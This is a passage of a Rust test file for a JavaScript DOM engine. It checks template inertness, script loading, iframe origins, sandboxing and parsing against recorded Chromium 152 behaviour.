    static DIR: std::sync::OnceLock<std::path::PathBuf> = std::sync::OnceLock::new();
    DIR.get_or_init(|| {
        let dir = std::env::temp_dir().join(format!("lfjs-tests-code-cache-{}", std::process::id()));
        // SAFETY: set once, before this process's first world (every test makes its worlds through World::new).
        unsafe { std::env::set_var("LFJS_CODE_CACHE", &dir) };
        // (Deleted with the process: 1,800 runs had left 3.3 GB in the temporary folder.)
        #[cfg(unix)]
        {
            unsafe extern "C" {
                fn atexit(f: extern "C" fn()) -> i32;
            }
            extern "C" fn delete() {
                let _ = std::fs::remove_dir_all(std::env::temp_dir().join(format!("lfjs-tests-code-cache-{}", std::process::id())));
            }
            // SAFETY: a function of this program, which touches nothing but that folder.
            unsafe { atexit(delete) };
        }
        dir
    })
    .clone()
}

impl World {
    fn new() -> World {
        World::with_memory(64 << 20)
    }

    /// A world of this memory limit (bytes).
    fn with_memory(limit: usize) -> World {
        test_code_cache();
        let mut state = Box::new(HostState::default());
        let user = (&mut *state) as *mut HostState as *mut c_void;
        let js = unsafe { lfjs_new(Some(host), user, limit, 1 << 20, LFJS_DOM) };
        assert!(!js.is_null(), "the DOM did not start");
        unsafe { lfjs_set_budget(js, 2000) };
        World { js, host: state }
    }

    /// A world made in the ports' hub of another (`lfjs_new_in_port_hub`: an iframe's page's, in its page's); None when
    /// the bridge refuses it.
    fn in_port_hub(hub: u64) -> Option<World> {
        test_code_cache();
        let mut state = Box::new(HostState::default());
        let user = (&mut *state) as *mut HostState as *mut c_void;
        let js = unsafe { lfjs_new_in_port_hub(Some(host), user, 64 << 20, 1 << 20, LFJS_DOM, hub) };
        if js.is_null() {
            return None;
        }
        unsafe { lfjs_set_budget(js, 2000) };
        Some(World { js, host: state })
    }

    /// A world whose host declared these capabilities (caps.rs) before the page loads.
    fn granted(caps: &str) -> World {
        let w = World::new();
        assert_eq!(unsafe { lfjs_set_capabilities(w.js, caps.as_ptr().cast(), caps.len()) }, 0, "{caps}");
        w
    }

    /// A world whose host trusts the content's bytecode (`trusted-bytecode`): the bytecode's own tests.
    fn trusted() -> World {
        World::granted("capability trusted-bytecode")
    }

    fn call(&self, name: &str, arg: &str) -> String {
        let name = CString::new(name).unwrap();
        let status = unsafe { lfjs_call(self.js, name.as_ptr(), arg.as_ptr().cast(), arg.len()) };
        unsafe { lfjs_run_jobs(self.js) };
        assert_eq!(status, LFJS_OK, "{}", self.error());
        self.text()
    }

    fn eval(&self, code: &str) -> String {
        let status = unsafe { lfjs_eval(self.js, code.as_ptr().cast(), code.len(), c"test.js".as_ptr(), 0) };
        unsafe { lfjs_run_jobs(self.js) };
        assert_eq!(status, LFJS_OK, "{}", self.error());
        self.text()
    }

    /// The user scrolled the window (`null`) and boxes (by host id): the host has them there, and reports it.
    fn scroll(&mut self, report: &[(&str, f64, f64)]) {
        for &(id, x, y) in report {
            self.host.scrolled.insert(id.to_string(), (x, y));
        }
        let list: Vec<String> = report.iter().map(|(id, x, y)| format!("[{id},{x},{y}]")).collect();
        self.call("__lily_scrolled", &format!("[{}]", list.join(",")));
    }

    fn text(&self) -> String {
        let mut length = 0usize;
        let p = unsafe { lfjs_text(self.js, &mut length) };
        unsafe { std::str::from_utf8(std::slice::from_raw_parts(p as *const u8, length)).unwrap().to_string() }
    }

    /// The text as bytes (an envelope lfjs_compile_to_bytecode left).
    #[allow(dead_code)]
    fn text_bytes(&self) -> Vec<u8> {
        let mut length = 0usize;
        let p = unsafe { lfjs_text(self.js, &mut length) };
        unsafe { std::slice::from_raw_parts(p as *const u8, length).to_vec() }
    }

    fn error(&self) -> String {
        let mut length = 0usize;
        let p = unsafe { lfjs_error(self.js, &mut length) };
        unsafe { std::str::from_utf8(std::slice::from_raw_parts(p as *const u8, length)).unwrap().to_string() }
    }
}

impl Drop for World {
    fn drop(&mut self) {
        unsafe { lfjs_free(self.js) };
    }
}

const PAGE: &str = r##"{"href":"file:///site/page.html","name":"frame","viewport":[400,300,1],"document":{"i":0,"t":"#document","c":[
 {"i":1,"t":"html","a":{},"c":[
  {"i":2,"t":"head","a":{},"c":[]},
  {"i":3,"t":"body","a":{},"c":[
   {"i":4,"t":"script","a":{},"r":"var early = document.getElementById('label');"},
   {"i":5,"t":"p","a":{"id":"label","class":"a b"},"c":[{"i":6,"x":"Clicks none"}]},
   {"i":7,"t":"div","a":{"id":"outer","onclick":"log.push('inline ' + event.target.id)"},"c":[
     {"i":8,"t":"button","a":{"id":"go"},"c":[{"i":9,"x":"Go "},{"i":10,"t":"b","a":{"id":"bold"},"c":[{"i":11,"x":"now"}]}]}]},
   {"i":12,"t":"script","a":{"src":"lib.js"},"r":""},
   {"i":13,"t":"script","a":{},"r":"var late = document.getElementById('label'); var log = []; late.textContent = 'Clicks zero';\ndocument.getElementById('go').addEventListener('click', e => log.push('go ' + e.eventPhase));\ndocument.body.addEventListener('click', () => log.push('body'), true);\nwindow.addEventListener('click', () => log.push('window'));\nlet shared = 1;"},
   {"i":14,"t":"script","a":{},"r":"shared++; console.log('ready', document.readyState, shared, fromFile);"}
  ]}]}]}}"##;

/// What a script of `src/tests/` answers on an ordinary page, held to what Chromium 152 answered.
fn as_chromium(script: &str, chromium: &str) {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let said = w.eval(script);
    let (said, chromium): (Vec<&str>, Vec<&str>) = (said.lines().collect(), chromium.lines().collect());
    let differing: Vec<_> = chromium.iter().enumerate().filter(|(i, line)| said.get(*i) != Some(*line)).map(|(i, line)| format!("Chromium {line}\n    here {}", said.get(i).unwrap_or(&""))).collect();
    assert!(differing.is_empty() && said.len() == chromium.len(), "{}", differing.join("\n"));
}

/// A template's contents belong to a document without a window; nodes are adopted as they come and go.
#[test]
fn security_a_templates_contents_have_a_document_of_their_own() {
    as_chromium(include_str!("tests/template_document.js"), include_str!("tests/template_document.txt"));
}

/// The scripts that the page's own markup has in a template are no scripts of the page: none is asked for, waited for nor
/// run as the page is read, and an import map in there maps nothing. Put in the page, copied or moved, they run: one that
/// was read as a script the parser runs was asked for at once, the page waiting for it, and no copy of it ever ran.
#[test]
fn a_templates_scripts_run_once_put_in_the_page() {
    const PAGE: &str = r##"{"href":"HREF"FLAG,"viewport":[400,300,1],"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"head","a":{},"c":[]},{"i":3,"t":"body","a":{},"c":[
      {"i":22,"t":"script","a":{},"r":"globalThis.ran = [];"},
      {"i":4,"t":"template","a":{"id":"t"},"c":[
       {"i":11,"t":"script","a":{},"r":"ran.push('inline ' + (document.currentScript ? 'current' : 'none'));"},
       {"i":12,"t":"script","a":{"src":"a.js"},"c":[]},
       {"i":13,"t":"script","a":{"type":"module"},"r":"ran.push('module');"},
       {"i":14,"t":"script","a":{"type":"module","src":"m.js"},"c":[]},
       {"i":15,"t":"script","a":{"async":"","src":"b.js"},"c":[]},
       {"i":16,"t":"script","a":{"defer":"","src":"c.js"},"c":[]},
       {"i":17,"t":"script","a":{"nomodule":""},"r":"ran.push('nomodule');"},
       {"i":18,"t":"script","a":{"type":"importmap"},"r":"{\"imports\":{\"mapped\":\"./lib.js\"}}"},
       {"i":21,"t":"template","a":{},"c":[{"i":19,"t":"script","a":{},"r":"ran.push('inner');"},{"i":20,"t":"script","a":{"src":"d.js"},"c":[]}]}
      ]},
      {"i":23,"t":"script","a":{},"r":"ran.push('page');"}]}]}]}}"##;
    let script = include_str!("tests/template_scripts.js");
    let script = script[script.find("(async").unwrap()..].trim_end();
    for (href, flag) in [("https://net.test/app/page", r#","network":true"#), ("file:///site/page.html", "")] {
        let mut w = World::new();
        for name in ["a.js", "b.js", "c.js", "d.js", "m.js"] {
            for address in [name.to_owned(), format!("/site/{name}"), format!("/app/{name}"), format!("https://net.test/app/{name}")] {
                w.host.web_scripts.insert(address, (format!("globalThis.ran.push('{name}');"), false));
            }
        }
        w.call("__lily_load", &PAGE.replace("HREF", href).replace("FLAG", flag));
        w.call("__lily_run", "");
        w.call("__lily_pump", "1");
        let asked: Vec<_> = w.host.asked.iter().filter(|(op, _)| op.starts_with("script.")).cloned().collect();
        let said = settle(&w, &format!("return await {script};"));
        let said = w.eval(&format!("JSON.parse({})", crate::json::quote(&said)));
        let chromium = include_str!("tests/template_scripts.txt");
        let differing: Vec<_> = chromium.lines().zip(said.lines()).filter(|(want, got)| want != got).map(|(want, got)| format!("Chromium {want}\n    here {got}")).collect();
        assert!(asked.is_empty() && differing.is_empty() && said.lines().count() == chromium.lines().count(), "{href}: asked as the page was read: {asked:?}\n{}\n{:?}", differing.join("\n"), w.host.console);
    }
}

/// The files of `module_scripts.js`: each says that it ran, and gives how many times it has.
fn module_files(w: &mut World) {
    let counts = |n: &str| (n.to_owned(), format!("globalThis.times_{0} = (globalThis.times_{0} ?? 0) + 1; ran.push('{n}'); export const times = globalThis.times_{0};", &n[..1]));
    let files = ["m.js", "o.js", "p.js", "q.js", "slow.js"].map(counts).into_iter().chain([
        ("n.js".to_owned(), "import './p.js'; ran.push('n.js');".to_owned()),
        ("bad.js".to_owned(), "ran.push('bad.js'); throw new Error('bad');".to_owned()),
        ("lone.js".to_owned(), "import './nothing.js'; ran.push('lone.js');".to_owned()),
        ("upper.js".to_owned(), "import './good.js'; import './lower.js'; ran.push('upper.js');".to_owned()),
        ("lower.js".to_owned(), "import './nothing2.js'; ran.push('lower.js');".to_owned()),
        ("good.js".to_owned(), "ran.push('good.js');".to_owned()),
    ]);
    for (name, text) in files {
        for query in ["", "?2"] {
            for address in [format!("/site/{name}{query}"), format!("/app/{name}{query}"), format!("https://net.test/app/{name}{query}")] {
                w.host.web_scripts.insert(address, (text.clone(), false));
            }
        }
    }
}

const MODULE_PAGE: &str = r##"{"href":"HREF"FLAG,"viewport":[400,300,1],"document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"head","a":{},"c":[]},{"i":3,"t":"body","a":{},"c":[SCRIPTS]}]}]}}"##;

/// A module runs once in a page, however many scripts and imports name it, and is asked for once, there or not; an inline
/// one runs after the insertion, of the text it had then, without a `load`.
#[test]
fn a_module_runs_once_whatever_names_it() {
    let script = include_str!("tests/module_scripts.js");
    let script = script[script.find("(async").unwrap()..].trim_end();
    for (href, flag) in [("https://net.test/app/page", r#","network":true"#), ("file:///site/page.html", "")] {
        let mut w = World::new();
        module_files(&mut w);
        w.call("__lily_load", &MODULE_PAGE.replace("HREF", href).replace("FLAG", flag).replace("SCRIPTS", ""));
        w.call("__lily_run", "");
        let said = settle(&w, &format!("return await {script};"));
        let said = w.eval(&format!("JSON.parse({})", crate::json::quote(&said)));
        let chromium = include_str!("tests/module_scripts.txt");
        let differing: Vec<_> = chromium.lines().zip(said.lines()).filter(|(want, got)| want != got).map(|(want, got)| format!("Chromium {want}\n    here {got}")).collect();
        assert!(differing.is_empty() && said.lines().count() == chromium.lines().count(), "{href}:\n{}\n{:?}", differing.join("\n"), w.host.console);
        // (By its address. In a folder's page a file is asked for as its script names it too, before.)
        let asked = |name: &str| w.host.asked.iter().filter(|(op, arg)| op == "script.load" && arg.ends_with(&format!("/{name}"))).count();
        assert_eq!(["m.js", "m.js?2", "o.js", "p.js", "q.js", "bad.js"].map(asked), [2, 1, 1, 1, 1, 1], "{href}: `m.js` and `m.js#here`");
        let mut missing: Vec<_> = w.host.asked.iter().filter(|(op, arg)| op == "script.load" && arg.contains("missing")).collect();
        let all = missing.len();
        missing.sort();
        missing.dedup();
        assert_eq!(missing.len(), all, "{href}: {missing:?}");
    }
}

/// The module scripts of a page's own markup: an inline one has no `load`, one that imports a module that is not there does
/// not run and has an `error` (Chromium 152: "ran | no dep error | data | data load").
#[test]
fn the_module_scripts_of_the_markup_tell_what_became_of_them() {
    let inline = |i: usize, text: &str| format!(r#"{{"i":{i},"t":"script","a":{{"type":"module","onload":"said.push('{i} load')","onerror":"said.push('{i} error')"}},"r":"{text}"}}"#);
    let of = |i: usize, src: &str| format!(r#"{{"i":{i},"t":"script","a":{{"type":"module","src":"{src}","onload":"said.push('{i} load')","onerror":"said.push('{i} error')"}},"c":[]}}"#);
    let scripts = [r#"{"i":4,"t":"script","a":{},"r":"globalThis.said = []; globalThis.ran = said;"}"#.to_owned(), inline(5, "said.push('5')"), inline(6, "import './nothing.js'; said.push('6')"), of(7, "m.js"), of(8, "lone.js"), of(9, "missing.js"), of(10, "m.js")];
    let mut w = World::new();
    module_files(&mut w);
    w.call("__lily_load", &MODULE_PAGE.replace("HREF", "file:///site/page.html").replace("FLAG", "").replace("SCRIPTS", &scripts.join(",")));
    w.call("__lily_run", "");
    w.call("__lily_pump", "50");
    let mut said: Vec<_> = w.eval("said.join()").split(',').map(str::to_owned).collect();
    // (An error's event is a task later than a load's.)
    said.sort();
    assert_eq!(said.join(","), "10 load,5,6 error,7 load,8 error,9 error,m.js", "{:?}", w.host.console);
}

/// The scripts that say `async = false` run in the order they were put in: an inline module waits for the file before it.
#[test]
fn an_inline_module_waits_for_the_ordered_file_before_it() {
    let mut w = World::new();
    module_files(&mut w);
    w.call("__lily_load", &MODULE_PAGE.replace("HREF", "https://net.test/app/page").replace("FLAG", r#","network":true"#).replace("SCRIPTS", ""));
    w.call("__lily_run", "");
    let on_its_way = |w: &mut World, yes: bool| w.host.web_scripts.iter_mut().filter(|(n, _)| n.ends_with("slow.js")).for_each(|(_, s)| s.1 = yes);
    on_its_way(&mut w, true);
    w.eval(
        "globalThis.ran = []; for (const [src, async, text] of [['slow.js', false], [null, false, 'in order'], [null, true, 'any time']]) {
           const s = document.createElement('script'); s.type = 'module'; s.async = async; if (src) s.src = src; else s.textContent = `ran.push('${text}')`; document.body.append(s); }",
    );
    w.call("__lily_pump", "100");
    assert_eq!(w.eval("ran.join()"), "any time");
    on_its_way(&mut w, false);
    w.call("__lily_pump", "200");
    w.call("__lily_pump", "300");
    assert_eq!(w.eval("ran.join()"), "any time,slow.js,in order");
}

/// A handler attribute (`onclick`) is a text until its element is in a document with a window.
#[test]
fn security_the_handler_attributes_of_inert_nodes_are_not_compiled() {
    as_chromium(include_str!("tests/inert_handlers.js"), include_str!("tests/inert_handlers.txt"));
}

/// The cases of a script of `src/tests/` (`{ parts, cases }`), each on a page of its own whose iframes run scripts, held to
/// what Chromium 152 answered: a line a case, its name first.
fn cases_as_chromium(script: &str, chromium: &str) {
    cases_on_page(PAGE, script, chromium);
}

fn cases_on_page(page: &str, script: &str, chromium: &str) {
    let mut differing = Vec::new();
    for line in chromium.lines() {
        let (name, wanted) = line.split_once(": ").unwrap_or_else(|| (line.trim_end_matches(':'), ""));
        let w = World::new();
        w.call("__lily_load", &page.replace("\"name\":\"frame\"", "\"name\":\"frame\",\"frameScripts\":true"));
        w.call("__lily_run", "");
        w.eval("globalThis.other = 'https://other.test'");
        let all = script[script.find("({").unwrap()..].trim_end();
        let said = settle(&w, &format!("const all = {all}; const p = all.parts(); await all.cases.{name}(p); return p.log.join(' | ');"));
        let said = w.eval(&format!("JSON.parse({})", crate::json::quote(&said)));
        if said != wanted {
            differing.push(format!("{name}\n    Chromium {wanted}\n        here {said}"));
        }
    }
    assert!(differing.is_empty(), "{}", differing.join("\n"));
}

/// The `load` or `error` of an image, a script, a sheet or an iframe is heard by whoever listens, wherever and however the
/// listener was added, in the order it always was (fireLoadOrError makes no event where nobody does).
#[test]
fn the_load_of_a_resource_is_heard_by_whoever_listens() {
    cases_as_chromium(include_str!("tests/load_listeners.js"), include_str!("tests/load_listeners.txt"));
}

/// The fragment of a data: address is no part of the picture, the script or the text in it (tests/data_fragments.js, run in
/// Chromium too).
#[test]
fn a_data_address_is_read_without_its_fragment() {
    cases_as_chromium(include_str!("tests/data_fragments.js"), include_str!("tests/data_fragments.txt"));
}

/// What a lazy image says of itself until it is near the window, and what makes it ask: the test's page has no window, its
/// host says that an image is near once it has a `data-near` (whose style brings it there in Chromium).
#[test]
fn a_lazy_image_waits_to_be_near_the_window() {
    let (script, chromium) = (include_str!("tests/lazy_images.js"), include_str!("tests/lazy_images.txt"));
    let mut differing = Vec::new();
    for line in chromium.lines() {
        let (name, wanted) = line.split_once(": ").unwrap();
        let mut w = World::new();
        w.host.tells_near = true;
        w.call("__lily_load", PAGE);
        w.call("__lily_run", "");
        let all = script[script.find("({").unwrap()..].trim_end();
        w.eval(&format!(
            "globalThis.said = undefined;
             (async () => {{ const all = {all}; const p = all.parts(); await all.cases.{name}(p); return p.log.join(' | '); }})().then((r) => {{ said = r; }}, (e) => {{ said = 'threw ' + e; }}); 0"
        ));
        for t in 1..4000 {
            let changes = w.call("__lily_mutations", "");
            for part in changes.split(r#"{"o":"attr","i":"#).skip(1) {
                let (id, rest) = part.split_once(',').unwrap();
                if rest.starts_with(r#""n":"data-near","v":"""#) {
                    w.call("__lily_images_near", &format!("[{id}]"));
                }
            }
            w.call("__lily_pump", &t.to_string());
        }
        let said = w.eval("String(said)");
        if said != wanted {
            differing.push(format!("{name}\n    Chromium {wanted}\n        here {said}"));
        }
    }
    assert!(differing.is_empty(), "{}", differing.join("\n"));
}

/// An image whose picture is still to come asks again as the host says that it came, not up to 800 ms later: `load`, and
/// what a page does then. By its address: the images that wait for others are not gone over. One the host says nothing of
/// asks again after a while, as before.
#[test]
fn an_image_is_told_as_its_picture_comes() {
    let address = |n: &str| format!("https://pictures.test/{n}.png\nno-cors");
    let mut w = World::new();
    w.host.coming = Some(["a", "b"].map(address).into());
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval("globalThis.told = []; for (const n of ['a', 'a', 'b']) { const i = new Image(); i.onload = i.onerror = () => told.push(n); i.src = `https://pictures.test/${n}.png`; }");
    w.call("__lily_pump", "1");
    let asked = |w: &World| w.host.asked.iter().filter(|(op, _)| op == "image.coming").map(|(_, a)| a.clone()).collect::<Vec<_>>();
    assert_eq!(asked(&w), ["a", "a", "b"].map(address));
    w.host.coming.as_mut().unwrap().remove(&address("a"));
    w.call("__lily_pictures_come", &format!("{}\t", address("a")));
    w.call("__lily_pump", "2");
    assert_eq!(w.eval("told.join()"), "a,a");
    assert_eq!(asked(&w)[3..], ["a", "a"].map(address), "not of the other");
    w.host.coming.as_mut().unwrap().clear();
    for t in 3..200 {
        w.call("__lily_pump", &t.to_string());
    }
    assert_eq!(w.eval("told.join()"), "a,a,b");
}

/// The `<base>` a document's addresses are read against, whatever comes, goes, moves or changes.
#[test]
fn addresses_are_read_against_the_first_base_with_an_href() {
    cases_as_chromium(include_str!("tests/base_element.js"), include_str!("tests/base_element.txt"));
}

/// An image taken from a document to another (an iframe's, a template's, DOMParser's): what it asks for, and what it says of it.
#[test]
fn a_moved_image_asks_for_its_new_document() {
    cases_as_chromium(include_str!("tests/moved_images.js"), include_str!("tests/moved_images.txt"));
}

/// What an iframe's about:blank or about:srcdoc page takes from the page that made it: its origin, whatever its `<base>`
/// names (another site's images, drawn in a canvas, were read back from it), and its base URL as it was then.
#[test]
fn security_a_frames_page_has_its_makers_origin_whatever_its_base_names() {
    let page = PAGE.replace("file:///site/page.html", "https://site.test/page.html");
    cases_on_page(&page, include_str!("tests/frame_origin.js"), include_str!("tests/frame_origin.txt"));
}

/// What such a page asks of the site its `<base>` names is asked as another site's: with CORS where Chromium has it (an
/// image's `crossorigin`, `fetch`, `XMLHttpRequest`, a font), and an image without it as one the page cannot read.
#[test]
fn security_a_frames_page_asks_the_site_its_base_names_as_another() {
    let mut w = World::new();
    w.host.web_pictures.insert("https://other.test/a.png".into(), Vec::new());
    w.call("__lily_load", &PAGE.replace("file:///site/page.html", "https://site.test/page.html").replace("\"name\":\"frame\"", "\"name\":\"frame\",\"frameScripts\":true"));
    w.call("__lily_run", "");
    settle(
        &w,
        "const f = document.createElement('iframe'); f.srcdoc = '<base href=\"https://other.test/\"><p>x'; document.body.append(f); await new Promise((r) => setTimeout(r, 60));
         const W = f.contentWindow, wait = () => new Promise((r) => setTimeout(r, 200));
         new W.Image().src = 'a.png?plain'; await wait(); const i = new W.Image(); i.crossOrigin = 'anonymous'; i.src = 'a.png?cors'; await wait();
         W.fetch('a.png?fetch').catch(() => {}); await wait(); const x = new W.XMLHttpRequest(); x.open('GET', 'a.png?xhr'); x.send(); await wait();
         new W.FontFace('f', 'url(a.png?font)').load().catch(() => {}); await wait(); return 1;",
    );
    let part = |asked: &str, name: &str| asked.split_once(&format!("\"{name}\":\"")).map_or("", |(_, rest)| rest.split('"').next().unwrap()).to_string();
    let asked: Vec<String> = w.host.later_asked.iter().map(|a| format!("{} {} {}", part(a, "url"), part(a, "mode"), part(a, "credentials"))).collect();
    assert_eq!(
        asked,
        [
            "https://other.test/a.png?plain no-cors include",
            "https://other.test/a.png?cors cors same-origin",
            "https://other.test/a.png?fetch cors same-origin",
            "https://other.test/a.png?xhr cors same-origin",
            "https://other.test/a.png?font cors same-origin"
        ]
    );
}

/// The same in a page of a world of its own, whose origin is the host's word: none for a sandbox without allow-same-origin
/// (Chromium's answer, for a srcdoc whose `<base>` names another site and for a page of the site), else the one around it.
#[test]
fn security_a_sandboxed_page_reads_back_no_sites_images() {
    let ask = |href: &str, opaque: bool, base: &str| {
        let told = format!("\"name\":\"frame\",\"frame\":true,\"crossOrigin\":{opaque},\"opaque\":{opaque},\"ancestors\":[\"https://site.test\"]");
        let w = World::new();
        w.call("__lily_load", &PAGE.replace("file:///site/page.html", href).replace("\"name\":\"frame\"", &told));
        w.call("__lily_run", "");
        w.eval(&format!("document.head.innerHTML = '{base}'"));
        let script = include_str!("tests/sandbox_origin.js");
        settle(&w, &format!("return await {}('https://site.test', 'https://other.test');", script[script.find("(async").unwrap()..].trim_end()))
    };
    const SANDBOXED: &str = r#""other: SecurityError | a.png: SecurityError | site: SecurityError | data: read | blob: read | blob:null/id | to any from null""#;
    assert_eq!(ask("about:srcdoc", true, r#"<base href="https://other.test/">"#), SANDBOXED);
    assert_eq!(ask("https://site.test/inner.html", true, ""), SANDBOXED);
    assert_eq!(
        ask("about:srcdoc", false, r#"<base href="https://other.test/">"#),
        r#""other: SecurityError | a.png: SecurityError | site: read | data: read | blob: read | blob:site/id | to site from site | to any from site""#
    );
}

/// A template the page's own markup has: its contents, made from what the host gives, are as inert.
#[test]
fn security_the_contents_of_a_template_in_the_page_are_inert() {
    let w = World::new();
    w.call("__lily_load", r##"{"href":"file:///site/t.html","document":{"i":0,"t":"#document","c":[{"i":1,"t":"html","a":{},"c":[{"i":2,"t":"body","a":{},"c":[
        {"i":3,"t":"template","a":{"id":"t"},"c":[{"i":4,"t":"p","a":{"id":"named","onclick":"globalThis.clicks = (globalThis.clicks ?? 0) + 1"},"c":[{"i":5,"x":"x"}]},{"i":6,"t":"x-made","a":{},"c":[]}]}
    ]}]}]}}"##);
    w.call("__lily_run", "");
    w.eval(
        "globalThis.made = [];
         customElements.define('x-made', class extends HTMLElement { constructor() { super(); made.push('made'); } connectedCallback() { made.push('connected'); } });
         globalThis.t = document.getElementById('t'); globalThis.p = t.content.firstChild; globalThis.copy = t.content.cloneNode(true).firstChild;
         globalThis.facts = [t.content.ownerDocument !== document, typeof named, made.length];
         p.click(); facts.push(typeof clicks);
         document.body.append(copy); copy.click(); facts.push(clicks);
         document.body.append(t.content); p.click(); facts.push(clicks, typeof p.onclick, made.join('+'), typeof named);",
    );
    // (Chromium 152's answers for the page `<template id=t>…` with the same script.)
    assert_eq!(w.eval("facts.join(' ')"), "true undefined 0 undefined 1 1 object made+connected object");
}

/// What a page reaches in a template of an iframe's document is of the iframe's realm, whoever reads it first.
#[test]
fn a_frames_template_contents_are_of_the_frames_realm() {
    as_chromium(include_str!("tests/frame_template.js"), include_str!("tests/frame_template.txt"));
}

/// And they keep that realm no longer than the iframe's document does.
#[test]
fn a_removed_iframe_whose_template_was_read_is_freed() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let (contexts, bytes) = realms_and_bytes(&w);
    w.eval(
        "globalThis.one = document.createElement('iframe'); document.body.appendChild(one); void one.contentWindow.Function;
         one.contentDocument.body.innerHTML = '<template><p></p></template>';
         { const t = one.contentDocument.body.firstChild; void [t.content.firstChild, t.content.ownerDocument.body]; }",
    );
    let (contexts_with, bytes_with) = realms_and_bytes(&w);
    w.eval("one.remove(); one = null;");
    let (contexts_after, bytes_after) = realms_and_bytes(&w);
    // (V8 says how many realms it has. Its bytes do not: with the realm freed each time, its heap rested at 3.1 or 4.8 MB,
    // as it kept or not a second copy of the bridge's own source, a mapped file of 1.5 MB. QuickJS counts no realm.)
    if cfg!(feature = "v8") {
        assert_eq!((contexts_with, contexts_after), (contexts + 1.0, contexts), "its realm made, then freed");
    } else {
        assert!(bytes_after < bytes + (bytes_with - bytes) / 2, "its realm freed: {bytes} bytes, {bytes_with} with it, {bytes_after} after");
    }
}

/// A noscript's content is text where scripts run and elements where they do not: in what is parsed into a template or its
/// contents and in a document without a window, but not in a template that the page's own markup has. Chromium 152 gives the
/// same kinds (1 an element, 3 a text): where they differ, a sanitizer reads one tree and the page has another.
#[test]
fn security_a_noscripts_content_is_read_as_chromium_reads_it_in_each_document() {
    as_chromium(
        include_str!("tests/noscript_kinds.js"),
        "template 1, element 3, template in markup 3, in contents 1, other document 1, outer 1, adjacent 1, around the template 3, range 1, unsafe 1, shadow in contents 1, moved out 3",
    );
}

/// The page's tree comes from its compiler with names alone; each element is of the namespace that the bridge's own parser
/// gives it (Chromium's: lilyframe-html's tests), whatever it is nested in.
#[test]
fn a_pages_foreign_elements_are_of_the_namespaces_the_parser_gives() {
    let names = [
        "svg", "math", "mi", "mo", "mn", "ms", "mtext", "annotation-xml", "annotation-xml encoding=Text/HTML", "annotation-xml encoding=x", "foreignObject",
        "desc", "title", "mglyph", "malignmark", "g", "q", "x-y",
    ];
    let mut seed = 5u64;
    let mut pages = vec!["<math><mi><b></b><mglyph><q>".to_string(), "<math><svg>".into(), "<svg><math>".into(), "<math><annotation-xml><svg>".into()];
    for n in 0..150 {
        let mut page = String::from(if n % 2 == 0 { "<math>" } else { "<svg>" });
        for _ in 0..2 + n % 6 {
            seed = seed.wrapping_mul(6364136223846793005).wrapping_add(1442695040888963407);
            page.push_str(&format!("<{}>", names[(seed >> 33) as usize % names.len()]));
        }
        pages.push(page);
    }
    let said = "const said = (e) => `${e.localName} ${e.namespaceURI.slice(-6)}(${[...e.children].map(said)})`;";
    let parser = World::new();
    parser.call("__lily_load", PAGE);
    // (As lilyframe-host's `write_json` writes it: names in lower case, no namespace.)
    parser.eval(&format!("{said} globalThis.said = said; const model = (e) => ({{ t: e.localName.toLowerCase(), a: Object.fromEntries([...e.attributes].map((a) => [a.name, a.value])), c: [...e.children].map(model) }}); globalThis.model = model;"));
    for page in pages {
        parser.eval(&format!("globalThis.read = new DOMParser().parseFromString('<!doctype html>{page}', 'text/html').documentElement"));
        let model = parser.eval("JSON.stringify({ href: 'file:///p.html', name: 'p', viewport: [400, 300, 1], document: { i: 0, t: '#document', c: [model(read)] } })");
        let world = World::new();
        world.call("__lily_load", &model);
        world.call("__lily_run", "");
        assert_eq!(world.eval(&format!("{said} said(document.documentElement)")), parser.eval("said(read)"), "{page}");
    }
}

/// A measure, not a test: 1,000 rows of ten elements cloned from a template and appended, ROWS_ROUNDS times (30), with an
/// img in each when ROWS_IMG is set. In a release build, `--ignored --nocapture`; the instructions of a round are those of
/// the process (`/usr/bin/time -l`) with rounds less those with none, over the rounds.
#[test]
#[ignore = "a measure"]
fn cost_of_rows_cloned_from_a_template() {
    let w = World::with_memory(512 << 20);
    unsafe { lfjs_set_budget(w.js, 60000) };
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let img = if std::env::var_os("ROWS_IMG").is_some() { "<img src='/x.png'>" } else { "<i>i</i>" };
    w.eval(&format!(
        "globalThis.t = document.createElement('template'); globalThis.list = document.createElement('div'); document.body.append(list);
         t.innerHTML = `<div class=\"row\"><span class=\"a\">1</span><span class=\"b\"><a href=\"#\">label</a></span><span class=\"c\"><b>x</b><em>y</em></span><p>text {img} <u>z</u></p></div>`;
         globalThis.round = () => {{ list.replaceChildren(); const start = performance.now(); for (let i = 0; i < 1000; i++) list.append(t.content.cloneNode(true)); return performance.now() - start; }}; 0"
    ));
    let rounds = std::env::var("ROWS_ROUNDS").ok().and_then(|n| n.parse().ok()).unwrap_or(30);
    let mut times = Vec::new();
    for at in 0..rounds {
        times.push(w.eval("round()").parse::<f64>().unwrap());
        w.call("__lily_mutations", "");
        w.call("__lily_pump", &format!("{}", 100 + at * 20));
    }
    times.sort_by(f64::total_cmp);
    if let (Some(best), Some(middle)) = (times.first(), times.get(times.len() / 2)) {
        println!("ROWS best {best:.3} median {middle:.3} ms, elements {}", w.eval("list.querySelectorAll('*').length"));
    }
}

/// The host says the page's doctype and mode (`d`, `m`): a page without a doctype has none, is in quirks mode, and there
/// its classes and ids match in any case, as in Chromium.
#[test]
fn a_pages_doctype_and_mode_are_its_documents() {
    let page = |more: &str| PAGE.replacen("\"t\":\"#document\",", &format!("\"t\":\"#document\",{more}"), 1);
    let asked = "[document.compatMode, document.doctype && [document.doctype.name, document.doctype.publicId, document.doctype.systemId].join('|'),
        document.firstChild.nodeType, document.querySelectorAll('.A.B').length, document.querySelectorAll('#LABEL').length,
        document.getElementsByClassName('A').length, document.getElementById('LABEL') === null, document.scrollingElement.localName].join()";
    for (more, said) in [
        ("", "CSS1Compat,html||,10,0,0,0,true,html"),
        (r#""m":0,"d":["html","",""],"#, "CSS1Compat,html||,10,0,0,0,true,html"),
        (r#""m":1,"d":null,"#, "BackCompat,,1,1,1,1,true,body"),
        (r#""m":1,"d":["html","-//W3C//DTD HTML 3.2//EN",""],"#, "BackCompat,html|-//W3C//DTD HTML 3.2//EN|,10,1,1,1,true,body"),
